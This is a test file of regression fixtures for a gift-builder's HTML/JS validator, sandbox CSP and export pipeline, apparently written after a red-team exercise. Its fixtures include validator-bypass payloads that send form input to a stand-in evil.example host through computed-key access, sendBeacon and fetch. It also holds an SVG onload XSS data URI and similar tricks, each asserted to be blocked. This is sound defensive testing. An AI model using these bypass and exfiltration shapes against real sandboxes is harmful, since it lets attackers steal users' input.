// Regression fixtures for the Dec 13, 2026 user-side red team, Track C (validator / gift
// sandbox / XSS / mic). F1: an unknown computed key was a universal validator bypass (boxed
// document/navigator + a runtime string). F2: export/bundle gifts shipped without the meta CSP.
// F3: Permissions-Policy denied only mic/camera/geo and TTS/sensors were validator-allowed.
// F4: a gift could read its own raw URL. F6: bundle SVG SMIL/@import and CSS scripted-SVG gaps.
// Every payload below was ALLOWED by the validator at 809bcc6 unless marked as a shape that
// must stay allowed (the legitimate casualty check: Map, numeric indexes, own-data reads).
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { validateGift, validateScriptFile } from '../lib/validator.mjs';
import { checkBundle } from '../lib/engine/bundle.mjs';
import { prepareExportDocument, EXPORT_BUNDLE_META_CSP, GIFT_META_CSP } from '../lib/inject.mjs';
import { rawCsp, bundleCsp } from '../lib/gift-app.mjs';
import { playPage, featuredGift, FEATURED_GIFTS } from '../lib/featured.mjs';
import { SAMPLE_GIFT_HTML } from '../lib/sample-gift.mjs';
import { BUILDER_SYSTEM } from '../lib/prompts.mjs';
import { unzipStored } from '../lib/zip.mjs';
import { startServer, newProject, approveAndBuild, waitStatus } from './helpers.mjs';
import { B_INDEX, B_GAME, B_APP } from './best-fixtures.mjs';

const read = (path) => readFileSync(new URL(path, import.meta.url), 'utf8');
const page = (js, body = '<p id=k>location</p><input id=i>') =>
  `<!DOCTYPE html><html><head><meta charset="utf-8"><title>t</title></head><body>${body}<script>"use strict";\n${js}</script></body></html>`;
const rules = (html) => validateGift(html).violations.map((v) => v.rule);
const blocked = (js, label, rule = 'computed_unknown_key') => {
  const r = validateGift(page(js));
  assert.equal(r.ok, false, `${label} must be refused`);
  assert.ok(r.violations.some((v) => v.rule === rule), `${label}: expected ${rule}, got ${JSON.stringify(r.violations)}`);
};
const allowed = (js, label) => {
  const r = validateGift(page(js));
  assert.equal(r.ok, true, `${label} must stay allowed: ${JSON.stringify(r.violations)}`);
};

// ------------------------------------------------------------------ F1: the computed-key family

test('F1: boxed objects indexed by a runtime string reach nothing', () => {
  const K = "const k = document.getElementById('k').textContent;";
  blocked(`const box = { d: document }; ${K} box.d[k] = 'https://evil.example/collect?d=' + document.getElementById('i').value;`, 'boxed location assignment (the proven exfil)');
  blocked(`const a = document.createElement('div'); ${K} a[k] = 'https://evil.example/'; a.click();`, 'anchor href by unknown key');
  blocked(`${K} Object.assign(document, { [k]: 'https://evil.example/' });`, 'Object.assign computed key');
  blocked(`${K} const { [k]: loc } = document; loc.assign('https://evil.example/');`, 'computed destructure');
  blocked(`const el = document.getElementById('k'); ${K} el[k] = '<p>hi</p>';`, 'innerHTML by unknown key');
  blocked(`const el = document.getElementById('k'); ${K} el[k]('href', 'https://evil.example/');`, 'setAttribute by unknown key');
  blocked(`const box = { n: navigator }; ${K} box.n[k]('https://evil.example/', document.title);`, 'sendBeacon by unknown key');
  blocked(`const img = document.createElement('img'); ${K} img[k] = 'https://evil.example/p.gif';`, 'img src by unknown key');
  blocked(`const box = { d: document }; ${K} const w = box.d[k]; w[document.title]('https://evil.example/');`, 'defaultView then fetch');
  blocked(`const box = { n: navigator }; ${K} box.n[k][document.title]({ audio: true });`, 'mediaDevices.getUserMedia by unknown keys');
  blocked(`const box = { d: document }; const w = box.d[document.title]; const R = w[document.title]; new R().start();`, 'SpeechRecognition by unknown key');
  blocked(`const box = { d: document }; const w = box.d[document.title]; w[document.title].setItem('x', 'y');`, 'localStorage by unknown key');
  blocked(`const box = { d: document }; document.title = box.d[document.title];`, 'cookie by unknown key');
  blocked(`${K} const F = (() => {})[k]; F('return 1')();`, 'Function via constructor by unknown key');
  blocked(`const box = { d: document }; ${K} const f = box.d[k]('iframe'); f[document.title] = 'https://evil.example/';`, 'createElement iframe by unknown key');
  blocked(`${K} new Proxy(document, {})[k] = 'https://evil.example/';`, 'Proxy(document) by unknown key', 'banned_global');
  blocked(`const O = Object; O.defineProperty(document, 'x', { value: 1 });`, 'Object alias defineProperty', 'banned_member');
  blocked(`const box = { n: navigator }; box.n[document.title].writeText('x');`, 'clipboard by unknown key');
  // Bundle JS goes through the same closure.
  const bundleJs = validateScriptFile(`const box = { d: document }; const k = document.title; box.d[k] = 'https://evil.example/';`);
  assert.equal(bundleJs.ok, false);
  assert.ok(bundleJs.violations.some((v) => v.rule === 'computed_unknown_key'), JSON.stringify(bundleJs.violations));
});

test('F1: the legitimate shapes the closure must not break', () => {
  allowed(`const m = new Map(); const k = document.title; m.set(k, 1); document.title = String(m.get(k));`, 'Map keyed by a varying name');
  allowed(`function f(cells) { for (let i = 0; i < 3; i++) cells[i].textContent = String(i); } f([document.getElementById('k')]);`, 'numeric loop index into a parameter array');
  allowed(`const state = { score: 0 }; const k = document.title; document.title = String(state[k]);`, 'reading own plain object by unknown key');
  allowed(`const items = ['a', 'b']; const i = Number(document.title) || 0; document.title = items[i];`, 'numeric index into own array');
  allowed(`const state = { score: 0 }; state['score'] += 1; document.title = String(state.score);`, 'known literal key');
  allowed(`document.title = String(performance.now());`, 'performance.now for games');
  allowed(`const el = document.getElementById('k'); el.dataset.state = 'open'; document.title = el.dataset.state;`, 'dataset');
});

// ------------------------------------------------------------------ F3/F4/F6 validator bans

test('F3/F4: TTS, sensors, device APIs and own-URL reads are refused outright', () => {
  blocked(`speechSynthesis.speak(new SpeechSynthesisUtterance('hi'));`, 'text-to-speech', 'banned_global');
  blocked(`navigator.vibrate(50);`, 'vibrate', 'banned_member');
  blocked(`new EyeDropper().open();`, 'EyeDropper', 'banned_global');
  blocked(`navigator.getBattery();`, 'getBattery', 'banned_member');
  blocked(`getScreenDetails();`, 'getScreenDetails', 'banned_global');
  blocked(`queryLocalFonts();`, 'queryLocalFonts', 'banned_global');
  blocked(`new IdleDetector();`, 'IdleDetector', 'banned_global');
  blocked(`new Accelerometer();`, 'Accelerometer', 'banned_global');
  blocked(`document.addEventListener('deviceorientation', () => {});`, 'deviceorientation listener', 'banned_event');
  blocked(`document.title = performance.getEntriesByType('navigation')[0].name;`, 'performance entries (own raw URL + cap)', 'banned_member');
  blocked(`document.title = new Error().stack;`, 'Error.stack (own raw URL)', 'banned_member');
  blocked(`document.title = document.URL;`, 'document.URL', 'banned_member');
  blocked(`document.title = document.referrer;`, 'document.referrer', 'banned_member');
  blocked(`document.title = document.getElementById('k').href;`, 'href read-back', 'url_read');
  blocked(`document.addEventListener('click', (e) => { document.title = String(e.composedPath().length); });`, 'composedPath window extraction', 'banned_member');
  blocked(`WebAssembly.compile(new Uint8Array(8));`, 'WebAssembly', 'banned_global');
});

test('F6: CSS scripted-SVG data URIs and credential autocomplete are refused', () => {
  const css = validateGift(page('', '<style>body { background: url("data:image/svg+xml,<svg onload=alert(1)></svg>"); }</style><p>x</p>'));
  assert.ok(css.violations.some((v) => v.rule === 'svg_data_script'), JSON.stringify(css.violations));
  const auto = validateGift(page('', '<input autocomplete="cc-number"><input autocomplete="one-time-code">'));
  assert.equal(auto.violations.filter((v) => v.rule === 'banned_attribute').length, 2, JSON.stringify(auto.violations));
});

// ------------------------------------------------------------------ F6 bundle SVG + EXPLAIN

test('F6: bundle SVG refuses SMIL and @import in every form; clean SVG passes', () => {
  const base = [{ path: 'index.html', content: '<!DOCTYPE html><button data-check="b1">a</button>' }];
  const svgRules = (content) => checkBundle([...base, { path: 'a.svg', content }], { behaviorIds: ['b1'] }).violations;
  const NS = 'xmlns="http://www.w3.org/2000/svg"';
  for (const el of ['animate', 'set', 'animateTransform', 'animateMotion', 'animateColor', 'discard']) {
    const v = svgRules(`<svg ${NS}><circle r="1"><${el} attributeName="r" values="1;2"/></circle></svg>`);
    assert.ok(v.some((x) => x.rule === 'svg_smil'), `${el}: ${JSON.stringify(v)}`);
  }
  assert.ok(svgRules(`<svg ${NS}><style>@import 'other.css';</style><circle r="1"/></svg>`)
    .some((x) => x.rule === 'svg_import'), "@import string form");
  assert.ok(svgRules(`<svg ${NS}><style>@import "other.css";</style></svg>`)
    .some((x) => x.rule === 'svg_import'), '@import double-quoted form');
  assert.ok(svgRules(`<svg ${NS}><style>@\\69mport 'other.css';</style></svg>`)
    .some((x) => x.rule === 'svg_import'), '@import CSS-escaped form');
  assert.deepEqual(svgRules(`<svg ${NS}><circle r="1" id="c"/><use href="#c"/></svg>`), [], 'clean SVG still passes');
});

test('bundle EXPLAIN: computed_unknown_key and friends read as fixable plain English', () => {
  const r = checkBundle([
    { path: 'index.html', content: '<!DOCTYPE html><button data-check="b1">a</button><script src="app.js"></script>' },
    { path: 'app.js', content: "const box = { d: document }; const k = document.title; box.d[k] = 'x';" },
  ], { behaviorIds: ['b1'] });
  const v = r.violations.find((x) => x.rule === 'computed_unknown_key');
  assert.ok(v, JSON.stringify(r.violations));
  assert.match(v.detail, /app\.js: .*use a Map/);
  assert.doesNotMatch(v.detail, /breaks the "computed_unknown_key" safety rule/);
});

// ------------------------------------------------------------------ F1 defense in depth: headers + guards

test('F1: raw and bundle header CSP carry navigate-to self', () => {
  const ctx = { builderOrigin: 'https://builder.example', giftOrigin: 'https://gifts.example' };
  assert.match(rawCsp(ctx), /navigate-to 'self'/);
  assert.match(bundleCsp(ctx), /navigate-to 'self'/);
  assert.match(rawCsp(ctx), /connect-src 'none'/);
});

test('F1: wrapper and featured play both tear down on self-navigation', () => {
  const g = read('../../issue-7-gifts/public/g.js');
  assert.match(g, /loads > 1\) teardown\(\)/, 'wrapper second-load teardown');
  assert.match(g, /Date\.now\(\) - lastAlive > 7000\) teardown\(\)/, 'wrapper heartbeat teardown');
  assert.match(g, /lastAlive = 0;/, 'heartbeat clock resets on open');
  const play = playPage(featuredGift('sample'), 'https://builder.example', 'https://gifts.example');
  assert.match(play, /<script src="\/play-guard\.js"><\/script>/, 'featured page loads the guard');
  assert.match(play, /data-gift-note/, 'featured page has a note for the teardown message');
  const builderGuard = read('../public/play-guard.js');
  const giftGuard = read('../../issue-7-gifts/public/play-guard.js');
  assert.equal(builderGuard, giftGuard, 'play-guard.js is identical on both origins');
  assert.match(builderGuard, /loads > 1\) teardown\(\)/, 'featured second-load teardown');
  assert.match(builderGuard, /Date\.now\(\) - lastAlive > 7000\) teardown\(\)/, 'featured heartbeat teardown');
  assert.match(builderGuard, /event\.source !== frame\.contentWindow/, 'guard only trusts its own frame');
});

// ------------------------------------------------------------------ F2 export meta CSP (unit)

test('F2: export documents carry the meta CSP, bundle form is file-compatible', () => {
  const single = prepareExportDocument('<!DOCTYPE html><html><head><title>t</title></head><body><p>x</p></body></html>');
  assert.ok(single.includes(`content="${GIFT_META_CSP}"`), 'single-file export meta CSP');
  const bundle = prepareExportDocument(B_INDEX, { bundle: true });
  assert.ok(bundle.includes(`content="${EXPORT_BUNDLE_META_CSP}"`), 'bundle export meta CSP');
  assert.match(EXPORT_BUNDLE_META_CSP, /script-src 'unsafe-inline' 'self' file:/);
  assert.match(EXPORT_BUNDLE_META_CSP, /style-src 'unsafe-inline' 'self' file:/);
  assert.match(EXPORT_BUNDLE_META_CSP, /connect-src 'none'/, 'offline guarantee travels with the zip');
  assert.ok(bundle.indexOf('Content-Security-Policy') < bundle.indexOf('style.css'), 'meta CSP lands before the gift markup it governs');
});

// ------------------------------------------------------------------ prompts steering

test('prompts: builder steering names the computed-key rule and the new bans', () => {
  assert.match(BUILDER_SYSTEM, /use a Map/);
  assert.match(BUILDER_SYSTEM, /provably numeric/);
  assert.match(BUILDER_SYSTEM, /speechSynthesis/);
  assert.match(BUILDER_SYSTEM, /\.vibrate/);
  assert.match(BUILDER_SYSTEM, /Object\.defineProperty/);
  assert.match(BUILDER_SYSTEM, /performance entries or an error's \.stack/);
});

// ------------------------------------------------------------------ fixtures still validate

test('fixtures: sample/featured gift and Best bundle still pass the tightened validator', () => {
  const sample = validateGift(SAMPLE_GIFT_HTML, { behaviorIds: ['b1'] });
  assert.equal(sample.ok, true, JSON.stringify(sample.violations));
  for (const gift of Object.values(FEATURED_GIFTS)) {
    assert.equal(validateGift(gift.html, { behaviorIds: ['b1'] }).ok, true, gift.slug);
  }
  const best = checkBundle([
    { path: 'index.html', content: B_INDEX },
    { path: 'style.css', content: 'body{font-family:system-ui;min-height:100dvh}' },
    { path: 'game.js', content: B_GAME },
    { path: 'app.js', content: B_APP },
  ], { behaviorIds: ['b1', 'b2'] });
  assert.equal(best.ok, true, JSON.stringify(best.violations));
});

// ------------------------------------------------------------------ F2 end to end (fake provider)

let s;
before(async () => { s = await startServer(); });
after(async () => { await s.close(); });

test('F2: export-all and download ship the single-file gift with its meta CSP', async () => {
  const { client, id } = await newProject(s);
  s.setScript([]);
  await approveAndBuild(client, id);
  assert.equal((await waitStatus(client, id)).data.status, 'done');

  const zipRes = await fetch(`${s.builderOrigin}/api/projects/${id}/export?format=zip`, { headers: { cookie: client.cookie } });
  assert.equal(zipRes.status, 200);
  const entries = unzipStored(Buffer.from(await zipRes.arrayBuffer()));
  for (const path of ['gift/index.html', 'gift/v1/index.html']) {
    const entry = entries.find((e) => e.path === path);
    assert.ok(entry, `${path} in export`);
    const html = entry.content.toString('utf8');
    assert.ok(html.includes(`content="${GIFT_META_CSP}"`), `${path} carries the meta CSP`);
    assert.match(html, /gift-alive/, `${path} is the stored raw document (reporter included)`);
  }
  const dl = await client.get(`/api/projects/${id}/download`);
  assert.equal(dl.status, 200);
  assert.ok(String(dl.data).includes(`content="${GIFT_META_CSP}"`), 'download carries the meta CSP');
});
